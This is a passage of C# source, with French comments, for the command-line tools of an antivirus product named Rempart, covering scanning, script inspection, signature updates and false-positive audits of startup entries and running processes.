﻿using System.Diagnostics;
using System.IO.Compression;
using System.Runtime.InteropServices;
using System.Text;
using Rempart.Core.Engine;
using Rempart.Core.Engine.Rules;
using Rempart.Core.Engine.Yara;
using Rempart.Core.Models;
using Rempart.Core.Services;
using Rempart.Core.Util;

namespace Rempart.Service.Cli;

/// <summary>
/// Outils en ligne de commande :
///   Rempart.Service.exe --scan &lt;fichier|dossier&gt;   analyse sans service
///   Rempart.Service.exe --selftest                  vérifie le moteur sur des échantillons inoffensifs générés en mémoire
/// </summary>
public static class CliTools
{
    /// <summary>Dossier de signatures supplémentaire passé par --sigdir (prioritaire).</summary>
    public static string? ExtraSignatureDirectory { get; set; }

    /// <summary>--no-yara : analyse sans les règles YARA (mesures de performance comparatives).</summary>
    public static bool DisableYara { get; set; }

    /// <summary>--no-brain : analyses sans le cerveau « programmes » (pour mesurer ce qu'il apporte).</summary>
    public static bool DisableBrain { get; set; }

    /// <summary>--brain-model : modèle du labo à utiliser à la place du modèle intégré.</summary>
    public static string? BrainModel { get; set; }

    /// <summary>--limit N : n'analyse que les N premiers fichiers (mesures rapides).</summary>
    public static int FileLimit { get; set; }

    /// <summary>--sensitivity standard|high|maximum : seuils utilisés par --scan.</summary>
    public static Sensitivity Sensitivity { get; set; } = Sensitivity.Standard;

    internal static List<string> SignatureDirectories()
    {
        var dirs = new List<string>();
        if (!string.IsNullOrEmpty(ExtraSignatureDirectory))
        {
            dirs.Add(Path.GetFullPath(ExtraSignatureDirectory));
        }

        dirs.AddRange(RempartPaths.SignatureDirectories(includeUserCache: true));
        return dirs.Distinct(StringComparer.OrdinalIgnoreCase).ToList();
    }

    internal static ScanEngine CreateEngine(bool quiet = false)
    {
        var exclusions = new ExclusionManager(storePath: null);
        var signatures = new SignatureDatabase();
        var dirs = SignatureDirectories();
        foreach (string dir in dirs)
        {
            signatures.LoadDirectory(dir);
        }

        var rules = RuleEngine.LoadDefault(RempartPaths.Rules);
        var engine = new ScanEngine(signatures, rules, new TrustVerifier(), exclusions);
        var sw = Stopwatch.StartNew();
        engine.Yara = DisableYara ? YaraEngine.Empty : YaraEngine.LoadFromDirectories(dirs);
        if (!quiet && engine.Yara.RuleCount > 0)
        {
            Console.WriteLine($"(moteur YARA : {engine.Yara.RuleCount} règles chargées en {sw.Elapsed.TotalSeconds:F1} s)");
        }

        engine.ScriptBrainEnabled = !DisableBrain;
        engine.Brain = DisableBrain ? Rempart.Core.Engine.Ml.ProgramBrain.Empty
            : BrainModel is not null ? Rempart.Core.Engine.Ml.ProgramBrain.LoadFile(BrainModel)
            : Rempart.Core.Engine.Ml.ProgramBrain.LoadEmbedded();
        if (!DisableBrain)
        {
            engine.SignedBrain = Rempart.Core.Engine.Ml.ProgramBrain.LoadSigned();
            engine.Trust.Certificates = CertificateBook.Load(dirs);
        }

        if (!quiet && engine.Brain.IsLoaded)
        {
            Console.WriteLine($"(cerveau « programmes » : {(engine.Brain.Version.Length > 0 ? engine.Brain.Version : "modèle du labo")})");
        }

        return engine;
    }

    public static int CommandAudit() => ToolTests.CommandAudit(CreateEngine(quiet: true));

    /// <summary>
    /// Outil de développement : juge des lignes de commande lues dans un fichier (une par ligne :
    /// « étiquette TAB programme TAB parent TAB commande »), comme le ferait le blocage au lancement.
    /// </summary>
    public static int JudgeCommands(string file)
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine(quiet: true);
        var options = new ScanOptions();
        foreach (string line in File.ReadLines(file))
        {
            const char Tab = (char)9;
            var parts = line.Split(Tab, 4);
            if (parts.Length < 4)
            {
                continue;
            }

            var a = CommandLineAnalyzer.Analyze(engine.Rules, parts[1], parts[3], parts[2].Length > 0 ? parts[2] : null);
            string level = a.Score >= options.MaliciousThreshold ? "BLOQUE" : a.Score >= options.SuspiciousThreshold ? "PAUSE" : a.Score > 0 ? "VU" : "RIEN";
            string shown = parts[3].Length > 150 ? parts[3][..150] + "…" : parts[3];
            Console.WriteLine(string.Join(Tab, parts[0], level, a.Score, Path.GetFileName(parts[1]), shown));
            foreach (var f in a.Findings)
            {
                Console.WriteLine($"{Tab}{Tab}· {f.RuleId} {f.Score} {f.Description}");
            }

            // Programme absent de ce PC (charge d'un test) : le bouclier Processus le trouverait non signé, hors des dossiers
            // d'installation, donc « inconnu, surveillé » — ou déguisé s'il porte le nom d'un outil Sysinternals.
            string img = parts[1];
            if (!File.Exists(img) && img.EndsWith(".exe", StringComparison.OrdinalIgnoreCase) &&
                ScanEngine.GetLocationTrust(img) == ScanEngine.LocationTrust.None)
            {
                bool fake = ToolAbuse.IsSysinternalsName(img);
                Console.WriteLine(string.Join(Tab, parts[0], fake ? "PAUSE" : "VU", fake ? 60 : 5, "FICHIER",
                    fake ? "outil Microsoft déguisé (non signé)" : "programme inconnu non signé (surveillé)"));
            }

            // Bloc de script PowerShell écrit dans la commande (« & {…} », « -Command … ») : PowerShell le soumet à AMSI,
            // que le bouclier Scripts analyse comme un script en mémoire.
            if (InlinePowerShell(parts[1], parts[3]) is { } script)
            {
                var r = engine.ScanBuffer(Encoding.Unicode.GetBytes(script), "memoire.ps1", options, executed: true);
                string amsiLevel = r.Score >= options.MaliciousThreshold ? "BLOQUE" : r.Score >= options.SuspiciousThreshold ? "PAUSE" : r.Score > 0 ? "VU" : "RIEN";
                Console.WriteLine(string.Join(Tab, parts[0], amsiLevel, r.Score, "AMSI", script.Length > 150 ? script[..150] + "…" : script));
                foreach (var f in r.Findings)
                {
                    Console.WriteLine($"{Tab}{Tab}· {f.RuleId} {f.Score} {f.Description}");
                }
            }
        }

        return 0;
    }

    private static string? InlinePowerShell(string image, string command) =>
        Path.GetFileName(image).ToLowerInvariant() is "powershell.exe" or "pwsh.exe" ? CommandLineAnalyzer.InlineScript(command) : null;

    public static int SentinelBench(SentinelMode mode, int seconds, string? folder, bool ignoreLoad, string? plan) =>
        SentinelTools.Bench(CreateEngine(), mode, seconds, folder, ignoreLoad, SentinelTools.PlanFor(plan));

    // ------------------------------------------------------------------ Signatures

    public static int UpdateSignatures(string? outDir, string? abuseChKey)
    {
        Console.OutputEncoding = Encoding.UTF8;
        // Les signatures du service ne sont jamais remplacées directement : le paquet attend dans son dossier, et le service
        // l'adopte après le contrôle local sur les fichiers de ce PC (voir RuleHold), à son prochain démarrage.
        bool forService = outDir is null && RempartPaths.IsElevated();
        string target = outDir is not null
            ? Path.GetFullPath(outDir)
            : forService ? RempartPaths.SignatureStaging : RempartPaths.UserSignatureCache;
        Console.WriteLine($"Mise à jour des signatures dans {target}");
        Console.WriteLine("(simples téléchargements de listes publiques : aucune donnée de ce PC n'est envoyée)");
        Console.WriteLine();
        var result = SignatureUpdater.UpdateAsync(target, abuseChKey, m => Console.WriteLine("  " + m), CancellationToken.None)
            .GetAwaiter().GetResult();
        Console.WriteLine();
        Console.WriteLine(result.ToString());
        if (forService)
        {
            Console.WriteLine();
            Console.WriteLine("Le paquet attend le contrôle local : au prochain démarrage du service Rempart, les nouvelles règles sont essayées");
            Console.WriteLine("sur les fichiers de ce PC avant d'être adoptées (Paramètres > Base de signatures). Le plus simple reste le bouton");
            Console.WriteLine("« Mettre à jour les signatures » de l'application, qui fait tout de suite les deux.");
        }

        return result.YaraRules > 0 || result.IpAddresses > 0 ? 0 : 1;
    }

    /// <summary>Télécharge seulement les listes officielles de certificats retirés (~2 Mo), dans le dossier donné ou le cache de l'utilisateur.</summary>
    public static int UpdateCertificates(string? outDir)
    {
        Console.OutputEncoding = Encoding.UTF8;
        string target = outDir is null ? RempartPaths.UserSignatureCache : Path.GetFullPath(outDir);
        Directory.CreateDirectory(target);
        string path = Path.Combine(target, CertificateBook.FileName);
        using var http = new HttpClient { Timeout = TimeSpan.FromMinutes(2) };
        http.DefaultRequestHeaders.UserAgent.ParseAdd("Rempart-Updater/0.1");
        var (data, lists, wanted) = SignatureUpdater.FetchRevocationsAsync(http, File.Exists(path) ? File.ReadAllBytes(path) : null, CancellationToken.None)
            .GetAwaiter().GetResult();
        if (lists > 0)
        {
            File.WriteAllBytes(path, data);
        }

        var book = CertificateBook.Load([target]);
        Console.WriteLine($"{lists} listes officielles sur {wanted}, {book.RevokedCount} certificats retirés, {book.AbusedCount} détournés : {path}");
        return lists > 0 ? 0 : 1;
    }

    /// <summary>
    /// Ce que le cerveau « scripts » voit dans un script : langage, procédés de camouflage, capacités (en clair / cachées),
    /// couches décodées et commandes retrouvées (extraits courts), puis le verdict complet. Le script n'est jamais exécuté.
    /// </summary>
    /// <summary>
    /// Ce que Rempart comprend d'un fichier, en texte (outil du labo pour les fichiers ratés : le fichier, lui, ne sort jamais
    /// de la VM). Script : dépliage et bac à sable. Boîte (installateur, archive, image disque) : fichiers trouvés, commandes
    /// des actions personnalisées, verdict de chaque programme ou script. Programme : avis du modèle de détection. Puis le
    /// verdict complet et ses constats.
    /// </summary>
    public static int Inspect(string? path)
    {
        Console.OutputEncoding = Encoding.UTF8;
        if (path is null || !File.Exists(path))
        {
            Console.Error.WriteLine("Usage : --inspect <fichier>");
            return 2;
        }

        static string Short(string s, int max = 200)
        {
            string flat = new(s.Select(c => char.IsControl(c) ? ' ' : c).ToArray());
            return flat.Length <= max ? flat : flat[..max] + $"… ({flat.Length} caractères)";
        }

        string ext = Path.GetExtension(path).ToLowerInvariant();
        var info = new FileInfo(path);
        Console.WriteLine($"Fichier : {Path.GetFileName(path)} · {info.Length:N0} octets");
        if (Rempart.Core.Engine.ScriptAnalyzer.IsScriptExtension(ext) && info.Length <= 8 * 1024 * 1024)
        {
            return ScriptExplain(path);
        }

        var engine = CreateEngine(quiet: true);
        var options = new ScanOptions { UseCache = false };
        byte[] head = new byte[Math.Min(info.Length, 64 * 1024 * 1024)];
        // Liste du contenu : chaque fichier est jugé sans bac à sable (un installateur peut livrer des milliers de scripts) et
        // pendant une minute au plus ; le verdict complet, à la fin, l'utilise comme le fait la protection.
        var sandbox = Rempart.Core.Engine.Scripts.ScriptEmulator.IsolatedRunner;
        Rempart.Core.Engine.Scripts.ScriptEmulator.IsolatedRunner = null;
        var clock = System.Diagnostics.Stopwatch.StartNew();
        using (var fs = File.OpenRead(path))
        {
            fs.ReadExactly(head);
            fs.Position = 0;
            if (ShortcutReader.Read(head) is { } link)
            {
                Console.WriteLine($"Raccourci : cible « {Short(link.Target ?? "(aucune lisible)", 400)} »");
                Console.WriteLine($"  Arguments ({link.Arguments.Length} caractères) : {Short(link.Arguments, 1200)}");
                Console.WriteLine($"  Dossier de travail : {Short(link.WorkingDirectory ?? "-")} · icône : {Short(link.IconLocation ?? "-")} · nom : {Short(link.Name ?? "-")} · fenêtre : {link.ShowCommand}");
                Console.WriteLine("  Textes du fichier : " + Short(string.Join(" | ", ShortcutTexts(head)), 1500));
            }
            else if (ext == ".lnk")
            {
                Console.WriteLine("Raccourci illisible ou faux : " + Short(string.Join(" | ", ShortcutTexts(head)), 1500));
            }

            try
            {
                using var box = Rempart.Core.Engine.Containers.ContainerReader.Open(fs);
                if (box is not null)
                {
                    Console.WriteLine($"Boîte : {box.Format}");
                    int shown = 0;
                    foreach (var entry in box.Entries)
                    {
                        if (++shown > 150)
                        {
                            Console.WriteLine("  … (suite non montrée)");
                            break;
                        }

                        string verdict = "";
                        if (clock.Elapsed < TimeSpan.FromSeconds(60) && entry.Length <= 64L * 1024 * 1024)
                        {
                            try
                            {
                                var inner = engine.ScanBuffer(entry.Read(), entry.FullName, options, path, 1);
                                var top = inner.Findings.OrderByDescending(f => f.Score).FirstOrDefault();
                                verdict = $" → {inner.Verdict} ({inner.Score}/100){(top is null ? "" : " " + Short(top.RuleId + " " + top.Description, 160))}";
                            }
                            catch (Exception ex) when (ex is not OutOfMemoryException)
                            {
                                verdict = " → illisible : " + ex.Message;
                            }
                        }

                        Console.WriteLine($"  {entry.Length,10:N0} {Short(entry.FullName, 120)}{verdict}");
                    }

                    if (box is Rempart.Core.Engine.Containers.ICommandContainer commands)
                    {
                        foreach (var command in commands.Commands.Take(40))
                        {
                            Console.WriteLine($"  Commande ({command.Origin}) : {Short(command.CommandLine)}");
                        }

                        foreach (var command in commands.AutoStarts.Take(20))
                        {
                            Console.WriteLine($"  Au démarrage de Windows ({command.Origin}) : {Short(command.CommandLine)}");
                        }
                    }
                }
            }
            catch (Exception ex) when (ex is not OutOfMemoryException)
            {
                Console.WriteLine("Boîte illisible : " + ex.Message);
            }
        }

        if (head.Length > 2 && head[0] == (byte)'M' && head[1] == (byte)'Z' && engine.Brain.Evaluate(head) is { } brain)
        {
            Console.WriteLine($"Modèle de détection : probabilité {brain.Probability:P1} ({brain.Level})");
            foreach (var reason in brain.Reasons.Take(6))
            {
                Console.WriteLine($"  · {Short(reason.Text, 160)} ({reason.Weight:+0.00;-0.00})");
            }

            if (engine.Brain.Earlier(head) is { } earlier)
            {
                Console.WriteLine($"Avis du modèle d'avant ({earlier.Version}) : probabilité {earlier.Probability:P1} ({earlier.Level})");
            }
        }

        if (head.Length > 2 && head[0] == (byte)'M' && head[1] == (byte)'Z' && engine.SignedBrain.Evaluate(head) is { } signedBrain)
        {
            Console.WriteLine($"Modèle des programmes signés : probabilité {signedBrain.Probability:P1} ({signedBrain.Level}) — ne compte que si la signature est valable");
            foreach (var reason in signedBrain.Reasons.Take(4))
            {
                Console.WriteLine($"  · {Short(reason.Text, 160)} ({reason.Weight:+0.00;-0.00})");
            }
        }

        Rempart.Core.Engine.Scripts.ScriptEmulator.IsolatedRunner = sandbox;
        ProgramCard.Print(path, head);
        var signature = engine.Trust.Verify(path);
        Console.WriteLine($"Signature : {signature.Level}{(signature.Signer is { Length: > 0 } by ? " · " + Short(by, 100) : "")} · {signature.Detail}");
        var r = engine.ScanFile(path, options);
        Console.WriteLine($"Verdict complet : {r.Verdict} ({r.Score}/100) {r.ThreatName}");
        foreach (var f in r.Findings.OrderByDescending(f => f.Score).Take(16))
        {
            Console.WriteLine($"  · [{f.Score,3}] {f.RuleId} {Short(f.Description)}");
        }

        return 0;
    }

    /// <summary>Textes lisibles (6 caractères et plus, simples ou Unicode) d'un raccourci : ce qu'il reste quand sa cible est inhabituelle.</summary>
    private static IEnumerable<string> ShortcutTexts(byte[] data)
    {
        byte[] part = data.Length > 64 * 1024 ? data[..(64 * 1024)] : data;
        foreach (var encoding in new[] { Encoding.Unicode, Encoding.Latin1 })
        {
            foreach (int shift in encoding == Encoding.Unicode ? new[] { 0, 1 } : new[] { 0 })
            {
                foreach (System.Text.RegularExpressions.Match m in System.Text.RegularExpressions.Regex.Matches(encoding.GetString(part, shift, part.Length - shift), "[ -~]{6,}"))
                {
                    yield return m.Value.Trim();
                }
            }
        }
    }

    /// <summary>
    /// Contrôle des scripts Node et web SAINS (dossier, ou @liste) : chacun passe par les trois décors du bac à sable, dans ce
    /// programme même (fichiers de confiance seulement), pendant une minute au plus. Aucun ne doit recevoir d'avis.
    /// </summary>
    public static int WebCheck(string? target)
    {
        Console.OutputEncoding = Encoding.UTF8;
        if (target is null)
        {
            Console.Error.WriteLine("Usage : --web-check <dossier | @liste>");
            return 2;
        }

        bool Wanted(string f) => Path.GetExtension(f).ToLowerInvariant() is ".js" or ".mjs" or ".cjs";
        var files = (target.StartsWith('@')
            ? File.ReadLines(target[1..]).Select(l => l.Trim()).Where(l => Wanted(l) && File.Exists(l))
            : Directory.EnumerateFiles(target, "*", new EnumerationOptions { RecurseSubdirectories = true, IgnoreInaccessible = true }).Where(Wanted)).ToList();
        var random = new Random(20261218);
        var sample = files.OrderBy(_ => random.Next()).ToList();
        var sw = Stopwatch.StartNew();
        int done = 0, gestures = 0, stopped = 0;
        var opinions = new System.Collections.Concurrent.ConcurrentBag<string>();
        Parallel.ForEach(sample, new ParallelOptions { MaxDegreeOfParallelism = Math.Clamp(Environment.ProcessorCount / 3, 1, 8) }, (file, state) =>
        {
            if (sw.Elapsed > TimeSpan.FromSeconds(55))
            {
                state.Stop();
                return;
            }

            try
            {
                var info = new FileInfo(file);
                if (info.Length is < 24 or > 3_000_000)
                {
                    return;
                }

                string text = Rempart.Core.Engine.ScriptAnalyzer.DecodeText(File.ReadAllBytes(file));
                string ext = Path.GetExtension(file);
                var report = Rempart.Core.Engine.Scripts.ScriptEmulator.Emulate(text, ext, Path.GetFileName(file));
                var evidence = Rempart.Core.Engine.Scripts.ScriptEmulator.Evidence(report);
                var opinion = Rempart.Core.Engine.Scripts.ScriptBrain.Examine(text, ext, evidence);
                Interlocked.Increment(ref done);
                _ = report.Events.Count > 0 ? Interlocked.Increment(ref gestures) : 0;
                _ = report.TimedOut ? Interlocked.Increment(ref stopped) : 0;
                if (opinion.Finding is { } finding)
                {
                    opinions.Add($"{finding.Score,3}  {file}\n       {finding.Description}");
                }
            }
            catch (Exception ex) when (ex is IOException or UnauthorizedAccessException)
            {
                // fichier occupé ou protégé
            }
        });

        Console.WriteLine($"{done} script(s) sain(s) exécuté(s) sur {files.Count} en {sw.Elapsed.TotalSeconds:F0} s ; {gestures} avec des gestes, {stopped} arrêté(s) par le temps ; {opinions.Count} avis :");
        foreach (string line in opinions.OrderByDescending(o => o))
        {
            Console.WriteLine(line);
        }

        return opinions.IsEmpty ? 0 : 1;
    }

    public static int ScriptExplain(string? path)
    {
        Console.OutputEncoding = Encoding.UTF8;
        if (path is null || !File.Exists(path))
        {
            Console.Error.WriteLine("Usage : --script-explain <fichier>");
            return 2;
        }

        static string Short(string s, int max = 160)
        {
            string flat = new(s.Select(c => char.IsControl(c) ? ' ' : c).ToArray());
            return flat.Length <= max ? flat : flat[..max] + $"… ({flat.Length} caractères)";
        }

        var sw = System.Diagnostics.Stopwatch.StartNew();
        string text = Rempart.Core.Engine.ScriptAnalyzer.DecodeText(File.ReadAllBytes(path));
        string ext = Path.GetExtension(path);
        // Outil d'explication : le bac à sable tourne quel que soit l'emplacement du fichier (programme isolé).
        var ran = Rempart.Core.Engine.Scripts.ScriptEmulator.IsSupported(ext)
            ? Rempart.Core.Engine.Scripts.ScriptEmulator.TryEmulate(text, ext, Path.GetFileName(path))
            : null;
        var opinion = Rempart.Core.Engine.Scripts.ScriptBrain.Examine(text, ext, ran);
        var u = opinion.Unfold;
        Console.WriteLine($"Langage : {u.Language} · dépliage en {sw.Elapsed.TotalMilliseconds:F0} ms{(u.Partial ? " (partiel)" : "")}, {u.Steps} chaînes reconstituées");
        Console.WriteLine($"Procédés : {(u.Techniques.Count == 0 ? "aucun" : string.Join(", ", u.Techniques))}");
        Console.WriteLine($"Capacités : {Rempart.Core.Engine.Scripts.ScriptBrain.Describe(opinion.Capabilities)}");
        Console.WriteLine($"  dont cachées : {Rempart.Core.Engine.Scripts.ScriptBrain.Describe(opinion.Hidden)}");
        foreach (var layer in u.Layers.Take(12))
        {
            Console.WriteLine($"Couche {layer.Depth} ({layer.How}, {layer.Language}) : {Short(layer.Text)}");
        }

        foreach (string command in u.Commands.Take(12))
        {
            Console.WriteLine($"Commande : {Short(command)}");
        }

        foreach (byte[] program in u.Programs)
        {
            Console.WriteLine($"Programme caché : {program.Length} octets, SHA-256 {Convert.ToHexString(System.Security.Cryptography.SHA256.HashData(program)).ToLowerInvariant()}");
        }

        if (ran is not null)
        {
            var rep = ran.Report;
            Console.WriteLine($"Décor : {rep.World}");
            string how = rep.Completed ? "exécuté jusqu'au bout" : rep.TimedOut ? "arrêté (temps écoulé)" : rep.Crashed ? "arrêté brutalement" : "arrêté : " + rep.Error;
            Console.WriteLine($"Bac à sable : {how} en {rep.ElapsedMs} ms, {rep.Events.Count} gestes");
            foreach (var e in rep.Events.Where(e => e.Kind is not ("member" or "call" or "set")).Take(30))
            {
                string where = e.Path is { Length: > 0 } p ? p + " " : "";
                string size = e.Base64 is { Length: > 0 } b ? $" [{b.Length * 3 / 4:N0} octets]" : e.Text is { Length: > 0 } t ? $" [{t.Length:N0} caractères]" : "";
                Console.WriteLine($"  {e.Kind} : {Short(where + e.Detail)}{size}");
            }

            if (ran.Summary() is { Length: > 0 } summary)
            {
                Console.WriteLine("  En bref : " + summary);
            }
        }
        else if (Rempart.Core.Engine.Scripts.ScriptEmulator.IsSupported(ext))
        {
            Console.WriteLine("Bac à sable : indisponible");
        }

        Console.WriteLine($"Avis : {opinion.Finding?.Score.ToString(System.Globalization.CultureInfo.InvariantCulture) ?? "aucun"} {opinion.Finding?.Description}");
        var engine = CreateEngine(quiet: true);
        var r = engine.ScanFile(path, new ScanOptions { UseCache = false });
        Console.WriteLine($"Verdict complet : {r.Verdict} ({r.Score}/100) {r.ThreatName}");
        foreach (var f in r.Findings.Take(12))
        {
            Console.WriteLine($"  · [{f.Score,3}] {f.RuleId} {Short(f.Description, 200)}");
        }

        if (r.Verdict == Verdict.Clean)
        {
            Console.WriteLine("Squelette (textes coupés, adresses désamorcées, inutilisable tel quel) :");
            Console.WriteLine("  " + Skeleton(text));
        }

        return 0;
    }

    /// <summary>
    /// Allure d'un script non reconnu, pour comprendre pourquoi sans sortir le fichier du labo : les mots gardent leur place, mais
    /// chaque texte ou suite de plus de 24 caractères est coupé, les adresses sont désamorcées et le tout s'arrête à 1 500 caractères.
    /// </summary>
    internal static string Skeleton(string text)
    {
        var sb = new StringBuilder();
        int run = 0;
        bool blank = false;
        var invisible = new Dictionary<char, int>();
        void Describe()
        {
            int total = invisible.Values.Sum();
            if (total >= 60)
            {
                sb.Append(System.Globalization.CultureInfo.InvariantCulture, $"[{total} caractères invisibles : ")
                    .Append(string.Join(", ", invisible.OrderByDescending(i => i.Value).Take(4).Select(i => $"U+{(int)i.Key:X4} ×{i.Value}"))).Append("] ");
            }

            invisible.Clear();
        }

        foreach (char c in text)
        {
            if (sb.Length >= 1500)
            {
                sb.Append('…');
                break;
            }

            if (Rempart.Core.Engine.Scripts.ScriptTells.IsInvisible(c))
            {
                if (!blank)
                {
                    sb.Append(' ');
                }

                invisible[c] = invisible.GetValueOrDefault(c) + 1;
                blank = true;
                run = 0;
                continue;
            }

            if (blank)
            {
                Describe();
            }

            blank = false;
            run = char.IsLetterOrDigit(c) || c is '+' or '/' or '=' or '_' or '-' ? run + 1 : 0;
            if (run == 25)
            {
                sb.Append('…');
            }

            if (run < 25)
            {
                sb.Append(c);
            }
        }

        Describe();
        return sb.ToString().Replace("http", "hxxp", StringComparison.OrdinalIgnoreCase).Replace("://", "[:]//", StringComparison.Ordinal);
    }

    /// <summary>
    /// Fichiers que le contrôle local des règles téléchargées examinerait sur ce PC (liste seulement : aucun fichier n'est
    /// ouvert), avec le temps pour les trouver.
    /// </summary>
    public static int RuleGateFiles()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var sw = System.Diagnostics.Stopwatch.StartNew();
        var byRoot = new Dictionary<string, int>(StringComparer.OrdinalIgnoreCase);
        int total = 0;
        foreach (string file in RuleGate.CandidateFiles())
        {
            total++;
            string[] parts = file.Split('\\');
            string key = parts.Length > 4 && parts[1].Equals("Users", StringComparison.OrdinalIgnoreCase)
                ? string.Join('\\', parts.Take(Math.Min(parts.Length - 1, parts[3].Equals("AppData", StringComparison.OrdinalIgnoreCase) ? 5 : 4)).Skip(3))
                : string.Join('\\', parts.Take(Math.Min(parts.Length - 1, 2)));
            byRoot[key] = byRoot.GetValueOrDefault(key) + 1;
        }

        Console.WriteLine($"{total:N0} fichiers à contrôler (limite {RuleGate.MaxFiles:N0}), trouvés en {sw.Elapsed.TotalSeconds:N1} s :");
        foreach (var (root, count) in byRoot.OrderByDescending(r => r.Value).Take(15))
        {
            Console.WriteLine($"  {count,8:N0}  {root}");
        }

        return 0;
    }

    /// <summary>
    /// Juge toutes les inscriptions de démarrage actuelles comme si elles venaient d'apparaître : vérifie que le bouclier
    /// « Démarrage automatique » ne prendrait pas les logiciels installés pour des menaces (faux positifs).
    /// </summary>
    public static int PersistenceAudit()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var engine = CreateEngine(quiet: true);
        var options = new ScanOptions { UseCache = false };
        var entries = Rempart.Service.Shields.PersistenceShield.CurrentEntries()
            .Where(c => !(c.Kind == Rempart.Service.Shields.PersistenceKind.SensitiveValue && string.IsNullOrEmpty(c.NewData)))
            .ToList();
        Console.WriteLine($"{entries.Count} inscription(s) de démarrage automatique sur ce PC :");
        var (startup, tasksAndServices) = Rempart.Service.Shields.PersistenceShield.CurrentFacts();
        Console.WriteLine($"Dans l'interface : {startup} lancée(s) avec Windows, {tasksAndServices} tâches et services.");
        Console.WriteLine();
        int suspicious = 0, malicious = 0;
        foreach (var change in entries.OrderBy(c => c.Label))
        {
            var v = Rempart.Service.Shields.PersistenceAnalyzer.Evaluate(change, engine, options);
            string level = v.Score >= options.MaliciousThreshold ? "MALVEILLANT" : v.Score >= options.SuspiciousThreshold ? "SUSPECT" : "ok";
            if (level == "SUSPECT")
            {
                suspicious++;
            }
            else if (level == "MALVEILLANT")
            {
                malicious++;
            }

            Console.ForegroundColor = level switch { "MALVEILLANT" => ConsoleColor.Red, "SUSPECT" => ConsoleColor.Yellow, _ => ConsoleColor.Green };
            Console.Write($"[{level,-11}] {v.Score,3}  ");
            Console.ResetColor();
            string data = change.NewData ?? "";
            Console.WriteLine($"{change.Label} — {(change.Name.Length == 0 ? "(par défaut)" : change.Name)} = {(data.Length > 110 ? data[..110] + "…" : data)}");
            if (level != "ok")
            {
                Console.WriteLine($"                   {v.Reason}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"Bilan : {entries.Count - suspicious - malicious} ordinaire(s), {suspicious} suspecte(s), {malicious} malveillante(s).");
        return malicious > 0 ? 1 : 0;
    }

    /// <summary>
    /// Audit « Discernement » : ce que le moteur de jugement penserait des programmes NON approuvés qui tournent en ce
    /// moment (threads démarrés hors de tout fichier, code en mémoire sans fichier). Sert à vérifier l'absence de faux
    /// positifs sur un vrai PC avant de livrer.
    /// </summary>
    public static int BehaviorAudit()
    {
        Console.OutputEncoding = Encoding.UTF8;
        var trust = new TrustVerifier();
        var options = new ScanOptions();
        int self = Environment.ProcessId, trusted = 0, unreadable = 0, watched = 0, pause = 0, stop = 0;
        Console.WriteLine("Programmes non approuvés en cours d'exécution (les programmes signés par un éditeur reconnu ne sont jamais jugés) :");
        Console.WriteLine();
        foreach (var p in Native.ProcessNative.Snapshot().OrderBy(p => p.ExeName, StringComparer.OrdinalIgnoreCase))
        {
            if (p.Pid <= 4 || p.Pid == self)
            {
                continue;
            }

            string? image = Native.ProcessNative.GetImagePath(p.Pid);
            if (image is null || image.Length < 3 || image[1] != ':')
            {
                unreadable++;
                continue;
            }

            bool abusable = Core.ProcessTracker.IsAbusable(image);
            var level = trust.Verify(image).Level;
            if ((!abusable && (level is TrustLevel.Microsoft or TrustLevel.Signed || Behavior.BehaviorJudge.IsStoreApp(image))) ||
                image.StartsWith(@"C:\Program Files\Rempart\", StringComparison.OrdinalIgnoreCase))
            {
                trusted++;
                continue;
            }

            watched++;
            var (factor, traits) = Behavior.BehaviorJudge.AssessReputation(image, level, abusable);
            var weights = new List<int>();
            var notes = new List<string>();
            var threads = Native.MemoryInspector.ThreadStarts(p.Pid);
            int hiddenThreads = threads.Count(t => Native.MemoryInspector.InspectAddress(p.Pid, t.Start).OutsideAnyFile);
            if (hiddenThreads > 0)
            {
                weights.Add(70);
                notes.Add($"{hiddenThreads} thread(s) démarré(s) hors de tout fichier");
            }

            if (!abusable)
            {
                var report = Native.MemoryInspector.Scan(p.Pid);
                if (report is null)
                {
                    notes.Add("mémoire illisible (droits)");
                }
                else if (report.HasJitRuntime)
                {
                    notes.Add("moteur à compilation à la volée : mémoire de code ignorée");
                }
                else
                {
                    if (report.CodeOutsideFiles.Count > 0)
                    {
                        weights.Add(report.HasWritableCodeOutsideFiles ? 35 : 20);
                        notes.Add($"{report.CodeOutsideFiles.Count} zone(s) de code sans fichier ({report.CodeOutsideFilesBytes / 1024} Ko" +
                                  $"{(report.HasWritableCodeOutsideFiles ? ", modifiables" : "")})");
                    }

                    var rwx = report.WritableModuleCode.Where(m => !string.Equals(m.Module, report.MainModule, StringComparison.OrdinalIgnoreCase))
                        .Select(m => m.Module).Distinct(StringComparer.OrdinalIgnoreCase).ToList();
                    if (rwx.Count > 0)
                    {
                        weights.Add(20);
                        notes.Add($"bibliothèque à code modifiable : {string.Join(", ", rwx.Take(3))}");
                    }
                }
            }

            int score = Behavior.BehaviorJudge.Combine(weights, factor);
            string verdict = score >= options.MaliciousThreshold ? "ARRÊT" : score >= options.SuspiciousThreshold ? "PAUSE" : "ok";
            if (verdict == "ARRÊT")
            {
                stop++;
            }
            else if (verdict == "PAUSE")
            {
                pause++;
            }

            Console.ForegroundColor = verdict switch { "ARRÊT" => ConsoleColor.Red, "PAUSE" => ConsoleColor.Yellow, _ => ConsoleColor.Green };
            Console.Write($"[{verdict,-5}] {score,3}  ");
            Console.ResetColor();
            Console.WriteLine($"{p.ExeName} (PID {p.Pid}) - {string.Join(", ", traits)}");
            Console.WriteLine($"                {image}");
            if (notes.Count > 0)
            {
                Console.WriteLine($"                {string.Join(" ; ", notes)}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"Bilan : {trusted} programme(s) approuvé(s) non jugé(s), {unreadable} illisible(s) (droits), {watched} surveillé(s) : " +
                          $"{watched - pause - stop} ordinaire(s), {pause} mis en pause, {stop} arrêté(s).");
        Console.WriteLine("Note : l'audit voit l'état actuel ; en temps réel, Rempart voit aussi les actions (threads créés dans d'autres programmes…).");
        return stop > 0 ? 1 : 0;
    }

    /// <summary>
    /// Contrôle anti-faux positifs des signatures de charges d'attaque : elles ne doivent correspondre à AUCUN programme
    /// légitime (toutes les DLL et EXE de System32 et Program Files sont passés au crible).
    /// </summary>
    public static int MemorySignatureCheck()
    {
        Console.OutputEncoding = Encoding.UTF8;
        int files = 0, hits = 0;
